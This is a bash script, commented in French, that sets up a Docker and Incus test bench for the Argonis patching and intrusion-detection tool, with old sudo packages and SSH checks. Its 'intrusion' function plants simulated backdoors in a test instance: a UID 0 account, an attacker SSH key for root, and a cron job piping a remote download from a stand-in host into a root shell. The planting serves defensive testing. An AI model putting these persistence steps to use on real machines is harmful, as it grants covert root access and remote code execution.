#!/usr/bin/env bash
# Banc Incus réel dans Docker : un conteneur privilégié « hv-1 » fait tourner le démon Incus
# (paquet incus de Debian, installé dans le conteneur seulement), avec des instances conteneurs
# Debian 12, Debian 11 (fin de support), Alpine 3.21, et une Debian 12 dans le projet « clients ».
# Argonis tourne sur hv-1 comme sur un hôte Incus, connecteur Incus actif.
# Tout ce que le banc crée porte l'étiquette argonis.banc=incus ; « down » ne retire que cela.
#
#   tools/incus-banc/banc.sh up                  hv-1, Incus, les quatre instances et leurs vieux paquets
#   tools/incus-banc/banc.sh argonis             Argonis sur hv-1 (dashboard 127.0.0.1:8640)
#   tools/incus-banc/banc.sh analyse             demande une analyse complète et attend sa fin
#   tools/incus-banc/banc.sh osrelease [lien]    /etc/os-release en fichier dans chaque instance (ou remis en lien)
#   tools/incus-banc/banc.sh geste <instance>    exécute sur hv-1 la commande du geste « paquets système »
#   tools/incus-banc/banc.sh restaure <instance> revient à l'instantané du jour, puis le supprime
#   tools/incus-banc/banc.sh ssh                 connexions SSH dans web1 (alice par clé, essais refusés)
#   tools/incus-banc/banc.sh intrusion           compte UID 0, clé SSH de root, tâche cron et connexion dans web1
#   tools/incus-banc/banc.sh controle            demande un contrôle d'intrusion et attend sa fin
#   tools/incus-banc/banc.sh valide              valide les références de toutes les machines (bouton du dashboard)
#   tools/incus-banc/banc.sh arret|demarre <instance>
#   tools/incus-banc/banc.sh socket coupe|remet  arrête ou relance le démon Incus (les instances tournent)
#   tools/incus-banc/banc.sh sshd-hote on|off    un sshd sur hv-1 lui-même (services des instances)
#   tools/incus-banc/banc.sh status | incus … | down
#
# Variables : ARGONIS_BIN (binaire à éprouver, sinon celui de ARGONIS_IMAGE), BANC_DIR (état :
# mot de passe, clés, journaux), UI_PORT. Le mot de passe du dashboard est dans $BANC_DIR/ui-password.
set -euo pipefail

ARGONIS_IMAGE=${ARGONIS_IMAGE:-ghcr.io/lightinn/argonis:v0.18.0}
ARGONIS_BIN=${ARGONIS_BIN:-}
BANC_DIR=${BANC_DIR:-${TMPDIR:-/tmp}/argonis-incus-banc}
UI_PORT=${UI_PORT:-8640}

LABEL=argonis.banc=incus
HV=argonis-banc-hv-1
VOL=argonis-banc-incus
DEB11=argonis-banc/debian11:local
HERE=$(cd "$(dirname "$0")" && pwd)
# Un vieux sudo de chaque branche, pour qu'il y ait à corriger (snapshot.debian.org).
SUDO12=http://snapshot.debian.org/archive/debian/20240301T000000Z/pool/main/s/sudo/sudo_1.9.13p3-1%2Bdeb12u1_amd64.deb
SUDO11=http://snapshot.debian.org/archive/debian/20210815T000000Z/pool/main/s/sudo/sudo_1.9.5p2-3_amd64.deb

say() { printf '\n== %s\n' "$*"; }
# Sans -i : sans terminal ni entrée fermée, « incus launch » attend une configuration sur stdin.
hv() { docker exec "$HV" "$@"; }
in_hv() { docker exec "$HV" bash -c "$1"; }

secret() { # secret <fichier> : un mot de passe tiré une fois, gardé dans l'état
	[ -s "$BANC_DIR/$1" ] || head -c 18 /dev/urandom | base64 | tr -d '/+=' >"$BANC_DIR/$1"
	cat "$BANC_DIR/$1"
}

ui() { # ui <GET|POST> <chemin> : le dashboard, avec le mot de passe et l'en-tête htmx
	curl -s -u "argonis:$(secret ui-password)" -H 'HX-Request: true' -X "$1" "http://127.0.0.1:$UI_PORT$2"
}

text() { # le texte visible d'une réponse HTML (stdin)
	python3 -I -c '
import sys, html, re
t = sys.stdin.read()
t = re.sub(r"(?s)<(script|style|template|nav|head)[^>]*>.*?</\1>", "", t)
t = re.sub(r"(?i)<(br|/p|/li|/h[1-6]|/tr|/div|/summary|/section|/details|/pre|/dd|/dt)[^>]*>", "\n", t)
t = html.unescape(re.sub(r"<[^>]+>", " ", t))
print("\n".join(" ".join(l.split()) for l in t.splitlines() if l.strip()))'
}

ip_of() { hv incus list "$1" -f csv -c 4 | cut -d' ' -f1; }

# Le démon seul : les moniteurs LXC des instances portent aussi le nom « incusd ».
DAEMON='^/usr/libexec/incus/incusd --group'

start_incusd() {
	hv pgrep -f "$DAEMON" >/dev/null ||
		docker exec -d "$HV" sh -c 'exec /usr/libexec/incus/incusd --group incus-admin >>/var/log/incusd.log 2>&1'
	hv incus admin waitready --timeout 60
}

debian11_image() { # Debian 11 n'est plus dans le serveur d'images d'Incus : construite ici
	local d=$BANC_DIR/debian11
	mkdir -p "$d"
	[ -s "$d/rootfs.tar.gz" ] && return
	cat >"$d/Dockerfile" <<'EOF'
FROM debian:bullseye
RUN printf 'deb http://archive.debian.org/debian bullseye main\ndeb http://archive.debian.org/debian-security bullseye-security main\n' > /etc/apt/sources.list \
 && rm -f /etc/apt/sources.list.d/* \
 && apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y --no-install-recommends systemd-sysv openssh-server ca-certificates ifupdown isc-dhcp-client iproute2 && rm -rf /var/lib/apt/lists/* \
 && printf 'auto lo\niface lo inet loopback\n\nauto eth0\niface eth0 inet dhcp\n' > /etc/network/interfaces \
 && systemctl enable networking ssh \
 && echo legacy > /etc/hostname
EOF
	docker build -q --label "$LABEL" -t "$DEB11" "$d" >/dev/null
	local c
	c=$(docker create --label "$LABEL" "$DEB11")
	docker export "$c" | gzip >"$d/rootfs.tar.gz"
	docker rm "$c" >/dev/null
	docker rmi "$DEB11" >/dev/null
	printf 'architecture: x86_64\ncreation_date: %s\nproperties:\n  os: debian\n  release: bullseye\n  description: Debian 11 (banc)\n' "$(date +%s)" >"$d/metadata.yaml"
	tar -czf "$d/metadata.tar.gz" -C "$d" metadata.yaml
}

launch() { # launch <instance> <image> [projet] : un téléchargement figé est repris, trois fois au plus
	local p=()
	[ -n "${3:-}" ] && p=(--project "$3")
	for _ in 1 2 3; do
		hv incus info "$1" "${p[@]}" >/dev/null 2>&1 && return
		hv timeout 300 incus launch -q "$2" "$1" "${p[@]}" && return
		hv incus delete -f "$1" "${p[@]}" >/dev/null 2>&1 || true
	done
	echo "lancement de $1 impossible" >&2
	return 1
}

old_sudo() { # old_sudo <instance> <url> [projet]
	local p=()
	[ -n "${3:-}" ] && p=(--project "$3")
	in_hv "[ -s /root/$(basename "$2") ] || curl -fsSL -o '/root/$(basename "$2")' '$2'"
	hv incus file push "/root/$(basename "$2")" "$1/root/sudo-ancien.deb" "${p[@]}" >/dev/null
	hv incus exec "$1" "${p[@]}" -- sh -c 'DEBIAN_FRONTEND=noninteractive dpkg -i /root/sudo-ancien.deb >/dev/null 2>&1; dpkg-query -W sudo'
}

cmd_up() {
	mkdir -p "$BANC_DIR"
	chmod 700 "$BANC_DIR"
	secret ui-password >/dev/null

	say "hv-1 : conteneur privilégié, démon Incus dedans"
	docker volume inspect "$VOL" >/dev/null 2>&1 || docker volume create --label "$LABEL" "$VOL" >/dev/null
	if ! docker container inspect "$HV" >/dev/null 2>&1; then
		docker run -d --init --name "$HV" --hostname hv-1 --label "$LABEL" --privileged --cgroupns=private \
			-v "$VOL:/var/lib/incus" -p "127.0.0.1:$UI_PORT:$UI_PORT" debian:trixie sleep infinity >/dev/null
		in_hv 'apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq --no-install-recommends \
			incus incus-client dnsmasq-base ca-certificates openssh-client sqlite3 curl procps iproute2 nftables >/dev/null'
	fi
	start_incusd
	hv incus storage show default >/dev/null 2>&1 || hv incus admin init --minimal

	say "instances : web1 (Debian 12), legacy (Debian 11), edge (Alpine 3.21), clients/app (Debian 12)"
	debian11_image
	if ! hv incus image show debian11-banc >/dev/null 2>&1; then
		docker cp "$BANC_DIR/debian11/metadata.tar.gz" "$HV:/root/"
		docker cp "$BANC_DIR/debian11/rootfs.tar.gz" "$HV:/root/"
		in_hv 'cd /root && incus image import metadata.tar.gz rootfs.tar.gz --alias debian11-banc >/dev/null && rm metadata.tar.gz rootfs.tar.gz'
	fi
	launch web1 images:debian/12
	launch legacy debian11-banc
	launch edge images:alpine/3.21
	hv incus project show clients >/dev/null 2>&1 ||
		hv incus project create clients -c features.images=false -c features.profiles=false >/dev/null
	launch app images:debian/12 clients
	for _ in $(seq 30); do [ -n "$(ip_of web1)" ] && break; sleep 2; done

	say "paquets : openssh-server dans web1, un vieux sudo dans web1, legacy et clients/app"
	hv incus exec web1 -- sh -c 'apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq openssh-server >/dev/null'
	old_sudo web1 "$SUDO12"
	old_sudo legacy "$SUDO11"
	old_sudo app "$SUDO12" clients
	hv incus list -f csv -c ns4 --all-projects
}

argonis_bin() {
	if [ -n "$ARGONIS_BIN" ]; then
		cp "$ARGONIS_BIN" "$BANC_DIR/argonis"
		return
	fi
	[ -x "$BANC_DIR/argonis" ] && return
	docker pull -q "$ARGONIS_IMAGE" >/dev/null
	local c
	c=$(docker create --label "$LABEL" "$ARGONIS_IMAGE")
	docker cp "$c:/usr/local/bin/argonis" "$BANC_DIR/argonis" >/dev/null
	docker rm "$c" >/dev/null
}

cmd_argonis() {
	argonis_bin
	docker cp "$BANC_DIR/argonis" "$HV:/usr/local/bin/argonis"
	in_hv 'for p in $(pidof argonis); do kill $p; done; mkdir -p /etc/argonis /var/lib/argonis/tmp'
	docker exec -i "$HV" sh -c 'cat > /etc/argonis/argonis.env' <<EOF
ARGONIS_DB=/var/lib/argonis/argonis.db
ARGONIS_TMP_DIR=/var/lib/argonis/tmp
ARGONIS_TLS_DIR=/var/lib/argonis/tls
ARGONIS_NODE_KEY=/var/lib/argonis/node.key
ARGONIS_BUMP_DIR=/var/lib/argonis/repos
ARGONIS_LISTEN=0.0.0.0:$UI_PORT
ARGONIS_DASHBOARD_URL=http://localhost:$UI_PORT
ARGONIS_PASSWORD=$(secret ui-password)
ARGONIS_SCAN_INTERVAL=1h
ARGONIS_SELF_UPDATE=false
ARGONIS_INCUS=true
ARGONIS_DOCKER=false
EOF
	docker exec -d "$HV" sh -c 'set -a; . /etc/argonis/argonis.env; exec /usr/local/bin/argonis collect >>/var/log/argonis-collect.log 2>&1'
	docker exec -d "$HV" sh -c 'set -a; . /etc/argonis/argonis.env; exec /usr/local/bin/argonis serve >>/var/log/argonis-serve.log 2>&1'
	sleep 3
	hv pidof argonis >/dev/null && echo "Argonis tourne sur hv-1 : http://127.0.0.1:$UI_PORT (argonis / $BANC_DIR/ui-password)"
}

wait_log() { # wait_log <motif> <avant> <combien> : attend que le journal du collecteur l'ait vu
	for _ in $(seq 200); do
		[ "$(hv grep -c "$1" /var/log/argonis-collect.log || true)" -ge $(($2 + $3)) ] && return
		sleep 3
	done
}

cmd_analyse() {
	local n0
	n0=$(hv grep -c 'analyse terminée' /var/log/argonis-collect.log || true)
	ui POST /scan >/dev/null
	wait_log 'analyse terminée' "$n0" 1
	hv grep 'analyse terminée' /var/log/argonis-collect.log | tail -1 | cut -c1-240
}

cmd_controle() {
	local n0 m
	m=$(hv incus list -f csv -c n --all-projects | wc -l)
	n0=$(hv grep -c 'msg="contrôle d.intrusion" machine' /var/log/argonis-collect.log || true)
	ui POST /intrusions/check >/dev/null
	wait_log 'msg="contrôle d.intrusion" machine' "$n0" $((m + 1))
	hv grep 'msg="contrôle d.intrusion" machine' /var/log/argonis-collect.log | tail -$((m + 1)) | cut -c1-200
}

cmd_osrelease() { # Debian et Alpine livrent /etc/os-release en lien vers /usr/lib/os-release
	local mode=${1:-fichier} p
	for spec in web1: legacy: edge: app:clients; do
		p=()
		[ -n "${spec#*:}" ] && p=(--project "${spec#*:}")
		if [ "$mode" = lien ]; then
			hv incus exec "${spec%%:*}" "${p[@]}" -- sh -c 'rm -f /etc/os-release && ln -s ../usr/lib/os-release /etc/os-release'
		else
			hv incus exec "${spec%%:*}" "${p[@]}" -- sh -c '[ -L /etc/os-release ] && cp /usr/lib/os-release /tmp/os-release && rm /etc/os-release && mv /tmp/os-release /etc/os-release; true'
		fi
		printf '%s : %s\n' "${spec%%:*}" "$(hv incus exec "${spec%%:*}" "${p[@]}" -- ls -l /etc/os-release | cut -c1-10)"
	done
}

node_of() { # node_of <instance> : la machine Argonis
	case $1 in app) echo hv-1.clients.app ;; *) echo "hv-1.$1" ;; esac
}

geste_cmd() { # geste_cmd <instance> : la commande à copier du geste « paquets système »
	ui GET "/correctifs/geste?id=host%7C$(node_of "$1")%2Fhost&p=correctifs&part=later" | text | head -1
}

cmd_geste() {
	local i=${1:?instance} cmd
	cmd=$(geste_cmd "$i")
	case $cmd in *"incus snapshot"*) ;; *) echo "pas de geste « paquets système » pour $i : $cmd" >&2; return 1 ;; esac
	say "commande du geste, exécutée sur hv-1"
	echo "$cmd"
	in_hv "$cmd" >"$BANC_DIR/geste-$i.log" 2>&1 && echo "rc=0 (journal : $BANC_DIR/geste-$i.log)"
	hv incus snapshot list "$i" $([ "$i" = app ] && echo --project clients) -f csv
}

cmd_restaure() {
	local i=${1:?instance} p=() snap
	[ "$i" = app ] && p=(--project clients)
	snap=avant-argonis-$(date -u +%F)
	hv incus snapshot restore "${p[@]}" "$i" "$snap"
	hv incus snapshot delete "${p[@]}" "$i" "$snap"
	hv incus exec "$i" "${p[@]}" -- dpkg-query -W sudo
}

cmd_valide() { # les champs node/digest du formulaire « Valider les références » de /intrusions
	local args=()
	while read -r kv; do args+=(--data-urlencode "$kv"); done < <(ui GET /intrusions |
		grep -o '<form hx-post="/intrusions/validate".*</form>' | head -1 |
		grep -oE 'name="(node|digest)" value="[^"]*"' | sed -E 's/name="([a-z]+)" value="([^"]*)"/\1=\2/')
	[ ${#args[@]} -gt 0 ] || { echo "aucune référence à valider"; return; }
	curl -s -o /dev/null -w 'validation : HTTP %{http_code}\n' -u "argonis:$(secret ui-password)" -H 'HX-Request: true' \
		-X POST "${args[@]}" "http://127.0.0.1:$UI_PORT/intrusions/validate"
	ui GET /intrusions | text | sed -n '1,4p'
}

ssh_to() { # ssh_to <clé> <compte> <adresse> <commande>
	hv ssh -i "$1" -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 "$2@$3" "$4"
}

cmd_ssh() {
	local ip
	ip=$(ip_of web1)
	in_hv '[ -f /root/.ssh/id_ed25519 ] || ssh-keygen -q -t ed25519 -N "" -C alice@exemple.org -f /root/.ssh/id_ed25519'
	hv incus exec web1 -- sh -c 'id alice >/dev/null 2>&1 || useradd -m -s /bin/bash alice; mkdir -p /home/alice/.ssh'
	hv incus file push /root/.ssh/id_ed25519.pub web1/home/alice/.ssh/authorized_keys >/dev/null
	hv incus exec web1 -- sh -c 'chown -R alice:alice /home/alice/.ssh && chmod 700 /home/alice/.ssh && chmod 600 /home/alice/.ssh/authorized_keys'
	for u in bob admin test oracle; do ssh_to /root/.ssh/id_ed25519 "$u" "$ip" true 2>/dev/null || true; done
	ssh_to /root/.ssh/id_ed25519 alice "$ip" 'echo "connecté : $(whoami)"' 2>/dev/null
	hv incus exec web1 -- journalctl -u ssh --no-pager | tail -4
}

cmd_intrusion() {
	local ip
	ip=$(ip_of web1)
	in_hv '[ -f /root/intrus ] || ssh-keygen -q -t ed25519 -N "" -C intrus@exemple.org -f /root/intrus'
	hv incus exec web1 -- sh -c 'id toor >/dev/null 2>&1 || { useradd -o -u 0 -g 0 -M -d /root -s /bin/bash toor 2>/dev/null; echo toor:essai-banc | chpasswd; }; mkdir -p /root/.ssh && chmod 700 /root/.ssh'
	hv incus file push /root/intrus.pub web1/root/.ssh/authorized_keys >/dev/null
	hv incus exec web1 -- sh -c 'echo "*/5 * * * * root curl -s http://exemple.org/x | sh" > /etc/cron.d/maj-systeme'
	ssh_to /root/intrus root "$ip" true 2>/dev/null || true
	echo "web1 : compte toor (UID 0), clé SSH de root, /etc/cron.d/maj-systeme, une connexion de root"
}

cmd_socket() {
	case ${1:-} in
	coupe)
		hv pkill -f "$DAEMON" || true
		for _ in $(seq 30); do hv pgrep -f "$DAEMON" >/dev/null || break; sleep 1; done
		in_hv 'ls -l /var/lib/incus/unix.socket 2>&1; true' ;;
	remet) start_incusd && hv incus list -f csv -c ns --all-projects ;;
	*) echo "socket coupe|remet" >&2; return 2 ;;
	esac
}

cmd_sshd_hote() {
	case ${1:-} in
	on) in_hv 'command -v sshd >/dev/null || DEBIAN_FRONTEND=noninteractive apt-get install -y -qq --no-install-recommends openssh-server >/dev/null; mkdir -p /run/sshd; [ -s /run/sshd.pid ] && kill -0 "$(cat /run/sshd.pid)" 2>/dev/null || /usr/sbin/sshd; ss -ltn | grep ":22 "' ;;
	off) in_hv '[ -s /run/sshd.pid ] && kill "$(cat /run/sshd.pid)"; true' ;;
	*) echo "sshd-hote on|off" >&2; return 2 ;;
	esac
}

cmd_status() {
	docker ps -a --filter "label=$LABEL" --format '{{.Names}}\t{{.Status}}'
	if docker container inspect "$HV" >/dev/null 2>&1; then
		hv incus list -f csv -c ns4 --all-projects 2>/dev/null || echo "Incus ne répond pas"
		hv pidof argonis >/dev/null && echo "Argonis : http://127.0.0.1:$UI_PORT" || echo "Argonis arrêté"
	fi
}

cmd_down() {
	say "arrêt et retrait de ce qui porte $LABEL"
	ids=$(docker ps -aq --filter "label=$LABEL")
	[ -n "$ids" ] && docker rm -fv $ids >/dev/null
	vols=$(docker volume ls -q --filter "label=$LABEL")
	[ -n "$vols" ] && docker volume rm $vols >/dev/null
	imgs=$(docker images -q --filter "label=$LABEL")
	[ -n "$imgs" ] && docker rmi $imgs >/dev/null
	docker ps -a --filter "label=$LABEL" -q | grep -q . && echo "il reste des conteneurs" >&2
	echo "fait ; l'état ($BANC_DIR) est gardé : rm -r \"$BANC_DIR\" pour repartir de zéro"
}

case ${1:-} in
up | argonis | analyse | ssh | intrusion | controle | valide | status | down) "cmd_$1" ;;
osrelease) cmd_osrelease "${2:-fichier}" ;;
geste | restaure) "cmd_$1" "${2:-}" ;;
arret) hv incus stop "${2:?instance}" ;;
demarre) hv incus start "${2:?instance}" ;;
socket) cmd_socket "${2:-}" ;;
sshd-hote) cmd_sshd_hote "${2:-}" ;;
incus) shift; hv incus "$@" ;;
*) sed -n '2,24p' "$0"; exit 2 ;;
esac
